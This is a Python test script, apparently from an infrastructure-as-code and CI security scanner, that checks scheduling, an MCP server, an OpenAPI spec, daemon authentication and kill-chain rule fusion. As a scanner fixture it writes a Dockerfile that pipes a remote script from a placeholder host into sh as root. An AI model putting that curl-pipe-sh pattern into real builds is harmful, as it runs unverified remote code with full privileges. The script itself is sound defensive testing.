"""verify_wave61.py -- Wave 61 v5.6.0 (60/60 Z3 Milestone, suite_xdist_plugin + LPT Scheduling, 27-Tool MCP & 31-Route OpenAPI) lock.

Locks every Wave 61 v5.6.0 invariant (offline, zero network I/O, zero PII, zero hardcoded local paths):
  1. `suite_xdist_plugin.py` (`PYTEST_DISABLE_PLUGIN_AUTOLOAD=1 python -m pytest -p suite_xdist_plugin -q verify_wave60.py`)
     + `run_suite.sort_lpt()` LPT ordering + `elapsed_s` persistence in isolated `REWB_SUITE_CACHE`.
  2. `mcp_server_stdio.py --self-check` (`tools >= 27`, `rewb_iac_scan`, `protocol == "2024-11-05"`).
  3. `openapi_spec.build_openapi_spec()` (`len(paths) >= 31`, `/iac-scan`) + ephemeral `WarmDaemonServer`
     (`127.0.0.1`) HTTP `401` unauth / `200` auth on `POST /iac-scan`.
  4. `convergent_apk_fusion.py` (`killchain.iac.public_cloud_data_exposure` +
     `killchain.cicd.supply_chain_remote_dropper`) + Z3 `60/60` `convergence_formal_verifier` +
     `pyproject.toml >= 5.6.0`.

    python verify_wave61.py
"""

import http.client
import json
import os
import shutil
import subprocess
import sys
import tempfile
import tomllib
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import async_daemon_client
import consumers  # noqa: F401
import convergence_formal_verifier
import convergent_apk_fusion
import mcp_server_stdio
import openapi_spec
import run_suite
import warm_daemon

PY = sys.executable


def _run_cmd(args: list[str], cli_env: dict[str, str]) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        args,
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        timeout=90,
        env=cli_env,
        cwd=str(HERE),
    )


def case_xdist_lpt_and_mcp(tmp_dir: Path, cli_env: dict[str, str]) -> dict:
    # 1. LPT scheduling order check
    ordered = run_suite.sort_lpt(
        [(0, "fast.py", []), (1, "slow.py", []), (2, "med.py", [])],
        {"fast.py": {"elapsed_s": 0.1}, "slow.py": {"elapsed_s": 12.5}, "med.py": {"elapsed_s": 3.0}},
    )
    lpt_order_ok = [item[1] for item in ordered] == ["slow.py", "med.py", "fast.py"]

    # 2. elapsed_s persistence in isolated REWB_SUITE_CACHE
    cache_file = tmp_dir / "w61_suite_cache.json"
    cache_env = dict(cli_env)
    cache_env["REWB_SUITE_CACHE"] = str(cache_file)
    run_res = _run_cmd([PY, str(HERE / "run_suite.py"), "--only", "cache_ttl", "--workers", "4"], cache_env)
    cache_data = json.loads(cache_file.read_text(encoding="utf-8")) if cache_file.is_file() else {}
    entries = cache_data.get("entries") or {}
    elapsed_persisted = any(isinstance(v, dict) and isinstance(v.get("elapsed_s"), (int, float)) for v in entries.values())
    lpt_ok = lpt_order_ok and run_res.returncode == 0 and elapsed_persisted

    # 3. suite_xdist_plugin via pytest with autoload disabled
    pt_env = dict(cli_env)
    pt_env["PYTEST_DISABLE_PLUGIN_AUTOLOAD"] = "1"
    pt_res = _run_cmd([PY, "-m", "pytest", "-p", "suite_xdist_plugin", "-q", "verify_cache_ttl.py"], pt_env)
    xdist_plugin_ok = pt_res.returncode == 0 and "1 passed" in pt_res.stdout

    # 4. MCP v6+ (27 tools incl. rewb_iac_scan)
    mcp_proc = _run_cmd([PY, str(HERE / "mcp_server_stdio.py"), "--self-check"], cli_env)
    mcp_payload = json.loads(mcp_proc.stdout.strip().splitlines()[-1]) if mcp_proc.returncode == 0 else {}
    tool_names = {t.get("name") for t in mcp_server_stdio.TOOL_DEFINITIONS}
    mcp_ok = (
        mcp_proc.returncode == 0
        and mcp_payload.get("ok") is True
        and int(mcp_payload.get("tools", 0)) >= 27
        and "rewb_iac_scan" in tool_names
        and mcp_payload.get("protocol") == "2024-11-05"
    )
    return {
        "lpt_ok": lpt_ok,
        "xdist_plugin_ok": xdist_plugin_ok,
        "mcp_tools": int(mcp_payload.get("tools", 0)),
        "mcp_ok": mcp_ok,
        "pass": lpt_ok and xdist_plugin_ok and mcp_ok,
    }


def case_openapi_and_daemon(tmp_dir: Path, iso_ledger: Path) -> dict:
    spec = openapi_spec.build_openapi_spec()
    paths = spec.get("paths") or {}
    openapi_ok = spec.get("openapi") == "3.1.0" and len(paths) >= 31 and "/iac-scan" in paths

    sample_df = tmp_dir / "Dockerfile"
    sample_df.write_text("FROM alpine:latest\nUSER root\nRUN curl -sSL https://example.invalid/s.sh | sh\n", encoding="utf-8")

    d_state = tmp_dir / "w61_daemon_state"
    d_state.mkdir(parents=True, exist_ok=True)
    prev_state = os.environ.get("REWB_STATE_DIR")
    prev_ledger = os.environ.get("REWB_LATENCY_LEDGER")
    os.environ["REWB_STATE_DIR"] = str(d_state)
    os.environ["REWB_LATENCY_LEDGER"] = str(iso_ledger)
    client = None
    unauth_401_ok = False
    auth_200_ok = False
    try:
        warm_daemon.daemon_start(state_dir_path=d_state, port=0, wait_s=30.0)
        meta = json.loads((d_state / "daemon.json").read_text(encoding="utf-8"))
        host = meta["host"]
        port = int(meta["port"])

        conn = http.client.HTTPConnection(host, port, timeout=15)
        try:
            conn.request("POST", "/iac-scan", body=b"{}", headers={"Content-Type": "application/json"})
            r1 = conn.getresponse()
            r1.read()
            unauth_401_ok = r1.status == 401
        finally:
            conn.close()

        client = async_daemon_client.WarmDaemonClient(state_dir=d_state)
        resp = client.request("/iac-scan", {"path": str(sample_df), "use_trivy": False}, method="POST")
        auth_200_ok = (resp.get("schema") or resp.get("schema_version")) == "rewb.iac_cicd_supplychain.v1" and bool(
            resp.get("findings")
        )
    finally:
        if client is not None:
            client.close()
        try:
            warm_daemon.daemon_stop(state_dir_path=d_state)
        except Exception:
            pass
        if prev_state is None:
            os.environ.pop("REWB_STATE_DIR", None)
        else:
            os.environ["REWB_STATE_DIR"] = prev_state
        if prev_ledger is None:
            os.environ.pop("REWB_LATENCY_LEDGER", None)
        else:
            os.environ["REWB_LATENCY_LEDGER"] = prev_ledger

    return {
        "routes": len(paths),
        "openapi_ok": openapi_ok,
        "unauth_401_ok": unauth_401_ok,
        "auth_200_ok": auth_200_ok,
        "pass": openapi_ok and unauth_401_ok and auth_200_ok,
    }


def case_fusion_z3_and_version() -> dict:
    findings = [
        {"rule": "iac.tf.public_wildcard_ingress_or_iam", "severity": "high", "message": "wildcard ingress"},
        {"rule": "iac.tf.unencrypted_storage_or_public_acl", "severity": "high", "message": "public acl"},
        {"rule": "cicd.gha.remote_script_pipe_exec", "severity": "high", "message": "curl | sh"},
        {"rule": "cicd.gha.unpinned_third_party_action", "severity": "medium", "message": "unpinned action"},
    ]
    fused = convergent_apk_fusion.fuse_apk_branches(findings)
    fired = set(fused.get("killchain_rules_fired") or [])
    fusion_ok = (
        "killchain.iac.public_cloud_data_exposure" in fired
        and "killchain.cicd.supply_chain_remote_dropper" in fired
    )

    z3_res = convergence_formal_verifier.verify_all_theorems(include_live_lattice=False)
    rules_checked = int(((z3_res.get("theorems") or {}).get("soundness") or {}).get("rules_checked", 0))
    z3_ok = z3_res.get("all_theorems_proved") is True and rules_checked >= 60

    ver_ok = False
    pyproj = HERE / "pyproject.toml"
    if pyproj.is_file():
        meta = tomllib.loads(pyproj.read_text(encoding="utf-8"))
        ver_str = str((meta.get("project") or {}).get("version") or "0.0.0")
        parts = tuple(int(p) for p in ver_str.split(".")[:3])
        ver_ok = parts >= (5, 6, 0)

    return {
        "fusion_ok": fusion_ok,
        "z3_rules_checked": rules_checked,
        "z3_ok": z3_ok,
        "ver_ok": ver_ok,
        "pass": fusion_ok and z3_ok and ver_ok,
    }


def main() -> int:
    tmp_dir = Path(tempfile.mkdtemp(prefix="verify_wave61_"))
    try:
        tmp_ledger = tmp_dir / "latency_ledger.jsonl"
        live_ledger = HERE / "latency_ledger.jsonl"
        if live_ledger.is_file():
            shutil.copy2(live_ledger, tmp_ledger)
        tmp_state = tmp_dir / "rewb_state"
        tmp_state.mkdir(parents=True, exist_ok=True)
        cli_env = dict(os.environ)
        cli_env["REWB_LATENCY_LEDGER"] = str(tmp_ledger)
        cli_env["REWB_STATE_DIR"] = str(tmp_state)

        results = {
            "xdist_lpt_and_mcp": case_xdist_lpt_and_mcp(tmp_dir, cli_env),
            "openapi_and_daemon": case_openapi_and_daemon(tmp_dir, tmp_ledger),
            "fusion_z3_and_version": case_fusion_z3_and_version(),
        }
        overall = all(bool(v.get("pass")) for v in results.values())
        print(json.dumps(results, indent=2))
        print(f"PASS={overall}")
        return 0 if overall else 1
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)


if __name__ == "__main__":
    raise SystemExit(main())
